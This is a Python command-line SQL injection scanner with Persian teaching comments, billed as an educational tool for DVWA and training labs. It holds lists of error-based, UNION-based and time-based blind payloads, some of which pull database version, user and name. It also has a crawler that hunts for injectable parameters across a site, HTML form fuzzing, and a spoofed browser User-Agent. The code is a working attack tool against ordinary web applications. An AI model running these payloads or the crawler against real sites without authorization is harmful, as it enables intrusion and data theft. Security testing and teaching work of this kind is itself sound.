#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════╗
║        SQLi Scanner — Xerxes Bytes                   ║
║   SQL Injection Vulnerability Scanner                ║
║  Educational tool — ONLY on authorized targets       ║
╚══════════════════════════════════════════════════════╝

INSTALL:
  pip install requests beautifulsoup4

USAGE:
  python3 sqli_scanner.py                              # منو تعاملی
  python3 sqli_scanner.py -u "http://dvwa.local/vulnerabilities/sqli/?id=1&Submit=Submit"
  python3 sqli_scanner.py -u "http://target.com/page.php?id=1" --level 2
  python3 sqli_scanner.py --crawl "http://dvwa.local" --depth 2
  python3 sqli_scanner.py -u "http://target.com/login.php" --forms
"""

import sys
import os
import re
import argparse
import time
from urllib.parse import urlparse, urljoin, parse_qs, urlencode, urlunparse
from collections import defaultdict

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
    requests.packages.urllib3.disable_warnings()
    REQUESTS_OK = True
except ImportError:
    REQUESTS_OK = False

try:
    from bs4 import BeautifulSoup
    BS4_OK = True
except ImportError:
    BS4_OK = False


# ─── رنگ‌بندی ───────────────────────────────────────────────────────────────
class Color:
    GREEN   = "\033[92m"
    RED     = "\033[91m"
    YELLOW  = "\033[93m"
    CYAN    = "\033[96m"
    MAGENTA = "\033[95m"
    BLUE    = "\033[94m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    RESET   = "\033[0m"


def banner():
    print(f"""
{Color.RED}{Color.BOLD}
  ███████╗ ██████╗ ██╗     ██╗    ███████╗ ██████╗ █████╗ ███╗   ██╗
  ██╔════╝██╔═══██╗██║     ██║    ██╔════╝██╔════╝██╔══██╗████╗  ██║
  ███████╗██║   ██║██║     ██║    ███████╗██║     ███████║██╔██╗ ██║
  ╚════██║██║▄▄ ██║██║     ██║    ╚════██║██║     ██╔══██║██║╚██╗██║
  ███████║╚██████╔╝███████╗██║    ███████║╚██████╗██║  ██║██║ ╚████║
  ╚══════╝ ╚══▀▀═╝ ╚══════╝╚═╝    ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
{Color.RESET}
{Color.YELLOW}              Xerxes Bytes — SQLi Scanner v1.0{Color.RESET}
{Color.CYAN}         SQL Injection Vulnerability Detection{Color.RESET}
{Color.RED}   ⚠  ONLY use on DVWA, HackTheBox, TryHackMe, or your own apps{Color.RESET}
""")


# ══════════════════════════════════════════════════════
#   بخش اول: Payloadها
# ══════════════════════════════════════════════════════

# ─── Level 1: Error-based payloads ──────────────────────────────────────────
# این payloadها باعث میشن پایگاه داده خطا بده
# اگه خطای SQL در response ظاهر شد = آسیب‌پذیری وجود داره
ERROR_PAYLOADS = [
    "'",                    # ساده‌ترین — فقط یه quote
    "''",                   # دو quote
    "`",                    # backtick (MySQL)
    "\"",                   # double quote
    "')",                   # بستن پرانتز
    "'))",                  # بستن دو پرانتز
    "' OR '1'='1",          # کلاسیک OR injection
    "' OR '1'='1' --",      # با comment
    "' OR '1'='1' /*",      # با block comment
    "1' ORDER BY 1--+",     # تشخیص تعداد ستون‌ها
    "1' ORDER BY 2--+",
    "1' ORDER BY 3--+",
    "1 AND 1=1",            # Boolean-based
    "1 AND 1=2",
    "1 OR 1=1",
    "' AND '1'='1",
    "' AND '1'='2",
    "1; SELECT 1",          # Stacked queries
    "1'; SELECT 1--",
]

# ─── Level 2: UNION-based payloads ──────────────────────────────────────────
# UNION SELECT داده‌های پایگاه داده رو به response اضافه می‌کنه
UNION_PAYLOADS = [
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT 1--",
    "' UNION SELECT 1,2--",
    "' UNION SELECT 1,2,3--",
    "1' UNION SELECT NULL,NULL--+",
    "1' UNION SELECT NULL,NULL,NULL--+",
    "' UNION ALL SELECT NULL--",
    "' UNION ALL SELECT 1,2,3--",
    # استخراج اطلاعات سیستم
    "' UNION SELECT @@version--",
    "' UNION SELECT user(),database()--",
    "' UNION SELECT 1,@@version,3--",
    "' UNION SELECT 1,database(),3--",
]

# ─── Level 3: Time-based Blind payloads ──────────────────────────────────────
# اگه سرور با تأخیر جواب داد = آسیب‌پذیری وجود داره (حتی بدون خطا)
TIME_PAYLOADS = [
    "' AND SLEEP(3)--",           # MySQL
    "' AND SLEEP(3) AND '1'='1",
    "1' AND SLEEP(3)--+",
    "; WAITFOR DELAY '0:0:3'--",  # MSSQL
    "'; WAITFOR DELAY '0:0:3'--",
    "' AND (SELECT * FROM (SELECT(SLEEP(3)))a)--",
    "1 AND SLEEP(3)",
    "1; SELECT SLEEP(3)--",
    "' OR SLEEP(3)--",
]

# ─── خطاهای SQL برای تشخیص ──────────────────────────────────────────────────
# هر پایگاه داده پیام خطای متفاوتی داره
SQL_ERRORS = {
    "MySQL": [
        "you have an error in your sql syntax",
        "warning: mysql",
        "mysql_fetch_array()",
        "mysql_num_rows()",
        "supplied argument is not a valid mysql",
        "mysql_query()",
        "com.mysql.jdbc",
        "unclosed quotation mark",
    ],
    "PostgreSQL": [
        "pg_query()",
        "pg_exec()",
        "postgresql",
        "psycopg2",
        "unterminated quoted string",
        "syntax error at or near",
    ],
    "MSSQL": [
        "microsoft sql server",
        "odbc sql server driver",
        "sqlserver",
        "[microsoft][odbc",
        "unclosed quotation mark after the character string",
        "incorrect syntax near",
    ],
    "Oracle": [
        "ora-",
        "oracle error",
        "oracle.*driver",
        "warning.*oci_",
        "quoted string not properly terminated",
    ],
    "SQLite": [
        "sqlite_",
        "sqlite3::query",
        "warning.*sqlite_",
        "unrecognized token",
    ],
    "Generic": [
        "sql syntax",
        "sql error",
        "database error",
        "query failed",
        "invalid query",
        "syntax error",
        "unexpected end of sql",
    ],
}


# ══════════════════════════════════════════════════════
#   بخش دوم: HTTP Session
# ══════════════════════════════════════════════════════

def create_session(timeout=15, cookie=None, headers=None):
    """ساخت session با تنظیمات مناسب"""
    session = requests.Session()

    retry = Retry(total=2, backoff_factor=0.5,
                  status_forcelist=[500, 502, 503])
    adapter = HTTPAdapter(max_retries=retry)
    session.mount("http://",  adapter)
    session.mount("https://", adapter)

    session.headers.update({
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/120.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml,*/*",
    })

    if headers:
        session.headers.update(headers)

    if cookie:
        # parse cookie string: "name=value; name2=value2"
        for part in cookie.split(";"):
            part = part.strip()
            if "=" in part:
                k, v = part.split("=", 1)
                session.cookies.set(k.strip(), v.strip())

    return session


# ══════════════════════════════════════════════════════
#   بخش سوم: تشخیص SQLi
# ══════════════════════════════════════════════════════

def detect_sql_error(response_text: str) -> tuple:
    """
    تشخیص خطای SQL در response

    چطور کار می‌کنه:
    - متن response رو با لیست پیام‌های خطای SQL مقایسه می‌کنیم
    - هر پایگاه داده پیام خطای خاص خودش رو داره
    - اگه پیدا شد = آسیب‌پذیری Error-based

    چرا مهمه؟
    - خطاهای SQL نشون می‌دن که input مستقیم به query رفته
    - می‌شه ازشون برای استخراج اطلاعات استفاده کرد
    """
    text_lower = response_text.lower()
    for db_type, patterns in SQL_ERRORS.items():
        for pattern in patterns:
            if pattern.lower() in text_lower:
                return True, db_type, pattern
    return False, None, None


def check_time_based(
    session, url, param, payload, method, data, timeout=15
) -> tuple:
    """
    تشخیص Time-based Blind SQLi

    اصل کار:
    - SLEEP(3) باعث میشه پایگاه داده ۳ ثانیه صبر کنه
    - اگه response واقعاً ۳ ثانیه طول کشید = آسیب‌پذیری وجود داره
    - این نوع را "Blind" می‌گن چون هیچ خطایی در response نمیشه

    نکته: باید زمان پایه رو اندازه بگیریم تا false positive نداشته باشیم
    """
    SLEEP_TIME = 3

    # درخواست بدون payload برای اندازه‌گیری زمان پایه
    try:
        t0 = time.time()
        if method == "GET":
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            params[param] = ["1"]
            new_query = urlencode(params, doseq=True)
            base_url = urlunparse(parsed._replace(query=new_query))
            session.get(base_url, timeout=timeout, verify=False)
        else:
            normal_data = dict(data)
            normal_data[param] = "1"
            session.post(url, data=normal_data, timeout=timeout, verify=False)
        baseline = time.time() - t0
    except Exception:
        baseline = 1.0

    # درخواست با payload
    try:
        t0 = time.time()
        if method == "GET":
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            params[param] = [payload]
            new_query = urlencode(params, doseq=True)
            test_url = urlunparse(parsed._replace(query=new_query))
            session.get(test_url, timeout=timeout + SLEEP_TIME + 2, verify=False)
        else:
            test_data = dict(data)
            test_data[param] = payload
            session.post(url, data=test_data,
                         timeout=timeout + SLEEP_TIME + 2, verify=False)
        elapsed = time.time() - t0
    except requests.exceptions.Timeout:
        elapsed = timeout + SLEEP_TIME  # timeout = تأخیر وجود داره
    except Exception:
        return False, 0

    # اگه response حداقل ۲.۵ ثانیه از baseline طولانی‌تر بود
    delay = elapsed - baseline
    return delay >= (SLEEP_TIME - 0.5), delay


def inject_param(url: str, param: str, payload: str) -> str:
    """
    جایگذاری payload در پارامتر URL

    مثال:
    url = "http://target.com/page.php?id=1&name=test"
    param = "id"
    payload = "' OR '1'='1"
    → "http://target.com/page.php?id=%27+OR+%271%27%3D%271&name=test"
    """
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)

    if param not in params:
        return url

    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


# ══════════════════════════════════════════════════════
#   بخش چهارم: اسکنر اصلی
# ══════════════════════════════════════════════════════

class SQLiScanner:
    """
    اسکنر SQL Injection

    انواع SQLi که تست می‌کنیم:
    1. Error-based: پایگاه داده خطا می‌ده → آسیب‌پذیری آشکار
    2. Boolean-based: رفتار متفاوت با true/false → آسیب‌پذیری پنهان
    3. Time-based Blind: تأخیر در response → آسیب‌پذیری کاملاً پنهان
    4. UNION-based: اضافه کردن داده به query → استخراج اطلاعات
    """

    def __init__(
        self,
        url:      str,
        level:    int   = 1,
        cookie:   str   = None,
        timeout:  int   = 10,
        delay:    float = 0,
        verbose:  bool  = False,
        method:   str   = "GET",
        data:     dict  = None,
    ):
        self.url     = url
        self.level   = level   # 1=error, 2=+union, 3=+time
        self.timeout = timeout
        self.delay   = delay
        self.verbose = verbose
        self.method  = method.upper()
        self.data    = data or {}
        self.session = create_session(timeout, cookie)

        self.results  = []
        self.tested   = 0
        self.start_t  = time.time()

    def get_params(self) -> list:
        """استخراج پارامترهای GET از URL"""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        return list(params.keys())

    def get_baseline(self) -> tuple:
        """
        دریافت response پایه برای مقایسه

        چرا مهمه؟
        - باید بدونیم response نرمال چقدره
        - برای تشخیص Boolean-based: تفاوت response با true vs false
        - برای تشخیص Time-based: تفاوت زمان response
        """
        try:
            if self.method == "GET":
                resp = self.session.get(
                    self.url, timeout=self.timeout, verify=False
                )
            else:
                resp = self.session.post(
                    self.url, data=self.data,
                    timeout=self.timeout, verify=False
                )
            return resp.status_code, len(resp.text), resp.text
        except Exception as e:
            print(f"  {Color.RED}[!] Cannot reach target: {e}{Color.RESET}")
            return None, None, None

    def test_param_error(self, param: str, base_text: str) -> list:
        """
        تست Error-based SQLi برای یه پارامتر

        الگوریتم:
        1. payload رو در پارامتر جایگذاری می‌کنیم
        2. request می‌فرستیم
        3. response رو برای خطاهای SQL بررسی می‌کنیم
        4. اگه خطا پیدا شد = آسیب‌پذیری!
        """
        findings = []

        for payload in ERROR_PAYLOADS:
            self.tested += 1

            if self.delay > 0:
                time.sleep(self.delay)

            try:
                if self.method == "GET":
                    test_url = inject_param(self.url, param, payload)
                    resp = self.session.get(
                        test_url, timeout=self.timeout, verify=False
                    )
                    resp_text = resp.text
                    resp_url  = test_url
                else:
                    test_data = dict(self.data)
                    test_data[param] = payload
                    resp = self.session.post(
                        self.url, data=test_data,
                        timeout=self.timeout, verify=False
                    )
                    resp_text = resp.text
                    resp_url  = self.url

            except Exception:
                continue

            # تشخیص خطای SQL
            found, db_type, pattern = detect_sql_error(resp_text)

            if found:
                # بررسی اینکه در response پایه هم این خطا نبوده
                if pattern.lower() not in base_text.lower():
                    finding = {
                        "type":    "Error-based",
                        "param":   param,
                        "payload": payload,
                        "db":      db_type,
                        "pattern": pattern,
                        "url":     resp_url,
                        "method":  self.method,
                    }
                    findings.append(finding)
                    self._print_finding(finding)
                    break  # پیدا شد، بقیه رو تست نکن

            if self.verbose:
                status_icon = "✔" if found else "✘"
                print(f"\r  {Color.DIM}{status_icon} [{param}] {payload[:40]:<40}{Color.RESET}",
                      end="", flush=True)

        return findings

    def test_param_union(self, param: str) -> list:
        """تست UNION-based SQLi"""
        findings = []

        for payload in UNION_PAYLOADS:
            self.tested += 1

            if self.delay > 0:
                time.sleep(self.delay)

            try:
                if self.method == "GET":
                    test_url = inject_param(self.url, param, payload)
                    resp = self.session.get(
                        test_url, timeout=self.timeout, verify=False
                    )
                else:
                    test_data = dict(self.data)
                    test_data[param] = payload
                    resp = self.session.post(
                        self.url, data=test_data,
                        timeout=self.timeout, verify=False
                    )

                # علائم UNION موفق:
                # - NULL در response
                # - اعداد 1,2,3 در response (از ستون‌های UNION)
                # - اطلاعات سیستم
                text = resp.text
                union_signs = [
                    "null" in text.lower() and "null" not in self.url.lower(),
                    re.search(r'\b(5\.7\.|8\.0\.|10\.\d+\.|MariaDB)', text),  # MySQL version
                    re.search(r'\b(PostgreSQL \d+|Oracle Database)', text),
                    "information_schema" in text.lower(),
                ]

                if any(union_signs):
                    finding = {
                        "type":    "UNION-based",
                        "param":   param,
                        "payload": payload,
                        "db":      "Unknown",
                        "url":     test_url if self.method == "GET" else self.url,
                        "method":  self.method,
                    }
                    findings.append(finding)
                    self._print_finding(finding)
                    break

            except Exception:
                continue

        return findings

    def test_param_time(self, param: str) -> list:
        """تست Time-based Blind SQLi"""
        findings = []

        for payload in TIME_PAYLOADS[:5]:  # فقط ۵ payload اول برای سرعت
            self.tested += 1

            print(f"\r  {Color.YELLOW}[~] Testing time-based on [{param}]: "
                  f"{payload[:35]}...{Color.RESET}", end="", flush=True)

            found, delay = check_time_based(
                self.session, self.url, param, payload,
                self.method, self.data, self.timeout
            )

            if found:
                finding = {
                    "type":    "Time-based Blind",
                    "param":   param,
                    "payload": payload,
                    "db":      "MySQL/MSSQL",
                    "delay":   f"{delay:.1f}s",
                    "url":     self.url,
                    "method":  self.method,
                }
                findings.append(finding)
                print()
                self._print_finding(finding)
                break

        return findings

    def _print_finding(self, f: dict):
        """نمایش یه آسیب‌پذیری یافت‌شده"""
        type_colors = {
            "Error-based":     Color.RED,
            "UNION-based":     Color.MAGENTA,
            "Time-based Blind":Color.YELLOW,
        }
        color = type_colors.get(f["type"], Color.RED)

        print(f"\n  {color}{Color.BOLD}[VULNERABLE!]{Color.RESET}")
        print(f"  {'─'*55}")
        print(f"  Type    : {color}{f['type']}{Color.RESET}")
        print(f"  Param   : {Color.CYAN}{f['param']}{Color.RESET}")
        print(f"  Method  : {f['method']}")
        print(f"  Payload : {Color.YELLOW}{f['payload']}{Color.RESET}")
        if f.get("db"):
            print(f"  Database: {Color.GREEN}{f['db']}{Color.RESET}")
        if f.get("pattern"):
            print(f"  Pattern : {Color.DIM}{f['pattern']}{Color.RESET}")
        if f.get("delay"):
            print(f"  Delay   : {Color.YELLOW}{f['delay']}{Color.RESET}")
        print(f"  {'─'*55}\n")

    def scan_url_params(self) -> list:
        """اسکن پارامترهای URL"""
        params = self.get_params()

        if not params:
            print(f"  {Color.YELLOW}[!] No GET parameters found in URL{Color.RESET}")
            print(f"  {Color.DIM}    Try: http://target.com/page.php?id=1{Color.RESET}")
            return []

        print(f"\n  {Color.CYAN}[*] Found {len(params)} parameter(s): "
              f"{', '.join(params)}{Color.RESET}")

        # baseline
        status, size, base_text = self.get_baseline()
        if base_text is None:
            return []

        print(f"  {Color.DIM}[*] Baseline: status={status}, size={size}B{Color.RESET}\n")

        all_findings = []

        for param in params:
            print(f"  {Color.BOLD}[>>] Testing parameter: [{Color.CYAN}"
                  f"{param}{Color.RESET}{Color.BOLD}]{Color.RESET}")

            # Level 1: Error-based
            findings = self.test_param_error(param, base_text)
            all_findings.extend(findings)

            # Level 2: UNION-based
            if self.level >= 2:
                findings = self.test_param_union(param)
                all_findings.extend(findings)

            # Level 3: Time-based Blind
            if self.level >= 3:
                findings = self.test_param_time(param)
                all_findings.extend(findings)

            if not any(f["param"] == param for f in all_findings):
                print(f"  {Color.GREEN}[✔] Parameter [{param}] — "
                      f"no injection detected{Color.RESET}\n")

        return all_findings

    def scan_forms(self) -> list:
        """
        اسکن فرم‌های HTML

        چطور کار می‌کنه:
        1. صفحه رو دانلود می‌کنیم
        2. همه <form> رو با BeautifulSoup پیدا می‌کنیم
        3. همه <input> رو استخراج می‌کنیم
        4. هر input رو با payloadها تست می‌کنیم
        """
        if not BS4_OK:
            print(f"  {Color.RED}[!] beautifulsoup4 required for form scanning{Color.RESET}")
            print(f"  {Color.YELLOW}    pip install beautifulsoup4{Color.RESET}")
            return []

        print(f"\n  {Color.CYAN}[*] Scanning forms on: {self.url}{Color.RESET}")

        try:
            resp = self.session.get(self.url, timeout=self.timeout, verify=False)
        except Exception as e:
            print(f"  {Color.RED}[!] Cannot fetch page: {e}{Color.RESET}")
            return []

        soup  = BeautifulSoup(resp.text, "html.parser")
        forms = soup.find_all("form")

        if not forms:
            print(f"  {Color.YELLOW}[!] No forms found on this page{Color.RESET}")
            return []

        print(f"  {Color.GREEN}[+] Found {len(forms)} form(s){Color.RESET}\n")
        all_findings = []

        for i, form in enumerate(forms, 1):
            action = form.get("action", "")
            method = form.get("method", "get").upper()
            form_url = urljoin(self.url, action) if action else self.url

            # استخراج input‌ها
            inputs = {}
            for inp in form.find_all(["input", "textarea", "select"]):
                name  = inp.get("name")
                value = inp.get("value", "test")
                itype = inp.get("type", "text").lower()
                if name and itype not in ("submit", "button", "image", "reset", "checkbox", "radio", "file"):
                    inputs[name] = value

            if not inputs:
                continue

            print(f"  {Color.BOLD}[Form {i}]{Color.RESET} "
                  f"action={form_url}  method={method}")
            print(f"  {Color.DIM}  Inputs: {', '.join(inputs.keys())}{Color.RESET}\n")

            # تست هر input
            for field_name in inputs:
                print(f"  {Color.BOLD}[>>] Testing field: [{Color.CYAN}"
                      f"{field_name}{Color.RESET}{Color.BOLD}]{Color.RESET}")

                # baseline
                try:
                    if method == "POST":
                        base_resp = self.session.post(
                            form_url, data=inputs, timeout=self.timeout, verify=False
                        )
                    else:
                        base_resp = self.session.get(
                            form_url, params=inputs, timeout=self.timeout, verify=False
                        )
                    base_text = base_resp.text
                except Exception:
                    base_text = ""

                for payload in ERROR_PAYLOADS:
                    self.tested += 1
                    test_data = dict(inputs)
                    test_data[field_name] = payload

                    try:
                        if method == "POST":
                            r = self.session.post(
                                form_url, data=test_data,
                                timeout=self.timeout, verify=False
                            )
                        else:
                            r = self.session.get(
                                form_url, params=test_data,
                                timeout=self.timeout, verify=False
                            )

                        found, db, pattern = detect_sql_error(r.text)
                        if found and (not base_text or pattern.lower() not in base_text.lower()):
                            finding = {
                                "type":    "Error-based (Form)",
                                "param":   field_name,
                                "payload": payload,
                                "db":      db,
                                "pattern": pattern,
                                "url":     form_url,
                                "method":  method,
                            }
                            all_findings.append(finding)
                            self._print_finding(finding)
                            break

                    except Exception:
                        continue

                if not any(f["param"] == field_name for f in all_findings):
                    print(f"  {Color.GREEN}[✔] Field [{field_name}] — "
                          f"no injection detected{Color.RESET}\n")

        return all_findings

    def print_summary(self):
        """خلاصه نتایج"""
        elapsed = time.time() - self.start_t

        print(f"\n{'═'*60}")
        print(f"{Color.BOLD}  SCAN SUMMARY{Color.RESET}")
        print(f"{'═'*60}\n")
        print(f"  Target   : {Color.CYAN}{self.url}{Color.RESET}")
        print(f"  Level    : {self.level}")
        print(f"  Tested   : {self.tested} payloads")
        print(f"  Duration : {elapsed:.1f}s")
        print(f"  Found    : {Color.RED if self.results else Color.GREEN}"
              f"{len(self.results)} vulnerability(ies){Color.RESET}\n")

        if self.results:
            print(f"  {Color.RED}{Color.BOLD}⚠ VULNERABILITIES FOUND:{Color.RESET}\n")
            for r in self.results:
                color = Color.RED if "Error" in r["type"] else Color.YELLOW
                print(f"  {color}[{r['type']}]{Color.RESET} "
                      f"param=[{r['param']}] payload={r['payload'][:40]}")
            print(f"\n  {Color.YELLOW}[*] Recommended fix: Use prepared statements / parameterized queries{Color.RESET}")
            print(f"  {Color.YELLOW}[*] Never concatenate user input directly into SQL queries!{Color.RESET}")
        else:
            print(f"  {Color.GREEN}[✔] No SQL injection vulnerabilities detected{Color.RESET}")
            print(f"  {Color.DIM}    Try --level 3 for time-based tests{Color.RESET}")

        print(f"\n{'═'*60}\n")


# ══════════════════════════════════════════════════════
#   بخش پنجم: Crawler ساده
# ══════════════════════════════════════════════════════

def crawl_urls(base_url: str, session, depth: int = 1) -> list:
    """
    پیدا کردن URL‌های دارای پارامتر در یه سایت

    چطور کار می‌کنه:
    1. صفحه اصلی رو دانلود می‌کنیم
    2. همه لینک‌ها رو استخراج می‌کنیم
    3. URL‌هایی که پارامتر دارن رو نگه می‌داریم
    4. تا depth مشخص ادامه می‌دیم
    """
    if not BS4_OK:
        print(f"  {Color.RED}[!] beautifulsoup4 required for crawling{Color.RESET}")
        return []

    visited    = set()
    to_visit   = {base_url}
    param_urls = []
    base_domain= urlparse(base_url).netloc

    for _ in range(depth):
        next_visit = set()
        for url in to_visit:
            if url in visited:
                continue
            visited.add(url)

            try:
                resp = session.get(url, timeout=10, verify=False)
                soup = BeautifulSoup(resp.text, "html.parser")

                for a in soup.find_all("a", href=True):
                    href = urljoin(url, a["href"])
                    parsed = urlparse(href)
                    if parsed.netloc != base_domain:
                        continue
                    if parsed.query:
                        param_urls.append(href)
                    if href not in visited:
                        next_visit.add(href)

            except Exception:
                continue

        to_visit = next_visit

    # حذف duplicateها
    return list(set(param_urls))


# ══════════════════════════════════════════════════════
#   بخش ششم: منو تعاملی
# ══════════════════════════════════════════════════════

def interactive_mode():
    print(f"\n{Color.CYAN}{'─'*55}{Color.RESET}")
    print(f"{Color.BOLD}  SQLi SCANNER — Setup{Color.RESET}")
    print(f"{Color.CYAN}{'─'*55}{Color.RESET}\n")

    print(f"  {Color.DIM}Recommended targets:{Color.RESET}")
    print(f"  {Color.DIM}  • http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit{Color.RESET}")
    print(f"  {Color.DIM}  • http://testphp.vulnweb.com/listproducts.php?cat=1{Color.RESET}\n")

    url = input("  Target URL: ").strip()
    if not url:
        return
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    print(f"\n  {Color.BOLD}Scan level:{Color.RESET}")
    print(f"  {Color.GREEN}1{Color.RESET}  Error-based only (fast)")
    print(f"  {Color.YELLOW}2{Color.RESET}  + UNION-based")
    print(f"  {Color.RED}3{Color.RESET}  + Time-based Blind (slow)\n")

    try:
        level = int(input("  Level [1]: ").strip() or "1")
        level = max(1, min(3, level))
    except ValueError:
        level = 1

    scan_forms = input("  Scan HTML forms? [y/N]: ").strip().lower() == "y"
    cookie     = input("  Cookie (e.g. PHPSESSID=abc; security=low): ").strip() or None

    scanner = SQLiScanner(url=url, level=level, cookie=cookie)

    if scan_forms:
        scanner.results = scanner.scan_forms()
    else:
        scanner.results = scanner.scan_url_params()

    scanner.print_summary()


def main():
    banner()

    if not REQUESTS_OK:
        print(f"  {Color.RED}[!] requests not installed!{Color.RESET}")
        print(f"  {Color.YELLOW}    pip install requests beautifulsoup4{Color.RESET}\n")
        sys.exit(1)

    parser = argparse.ArgumentParser(
        description="SQLi Scanner — Xerxes Bytes"
    )
    parser.add_argument("-u", "--url",     type=str, help="Target URL with parameters")
    parser.add_argument("--level",         type=int, default=1, choices=[1,2,3],
                        help="Scan level: 1=error, 2=+union, 3=+time-based")
    parser.add_argument("--forms",         action="store_true",
                        help="Scan HTML forms")
    parser.add_argument("--crawl",         type=str,
                        help="Crawl website and find injectable URLs")
    parser.add_argument("--depth",         type=int, default=1,
                        help="Crawl depth (default: 1)")
    parser.add_argument("--cookie",        type=str,
                        help="Cookie string (e.g. 'PHPSESSID=abc')")
    parser.add_argument("--timeout",       type=int, default=10,
                        help="Request timeout (default: 10s)")
    parser.add_argument("--delay",         type=float, default=0,
                        help="Delay between requests (seconds)")
    parser.add_argument("-v", "--verbose", action="store_true")

    args = parser.parse_args()

    if args.crawl:
        print(f"  {Color.CYAN}[*] Crawling: {args.crawl} (depth={args.depth}){Color.RESET}")
        session   = create_session(10, args.cookie)
        urls      = crawl_urls(args.crawl, session, args.depth)
        print(f"  {Color.GREEN}[+] Found {len(urls)} URL(s) with parameters{Color.RESET}\n")

        for url in urls:
            print(f"  {Color.DIM}→ {url}{Color.RESET}")
            scanner = SQLiScanner(url=url, level=args.level, cookie=args.cookie,
                                  timeout=args.timeout, delay=args.delay)
            results = scanner.scan_url_params()
            scanner.results = results
            scanner.print_summary()
        return

    if not args.url:
        interactive_mode()
        return

    url = args.url
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    scanner = SQLiScanner(
        url     = url,
        level   = args.level,
        cookie  = args.cookie,
        timeout = args.timeout,
        delay   = args.delay,
        verbose = args.verbose,
    )

    if args.forms:
        scanner.results = scanner.scan_forms()
    else:
        scanner.results = scanner.scan_url_params()

    scanner.print_summary()


if __name__ == "__main__":
    main()
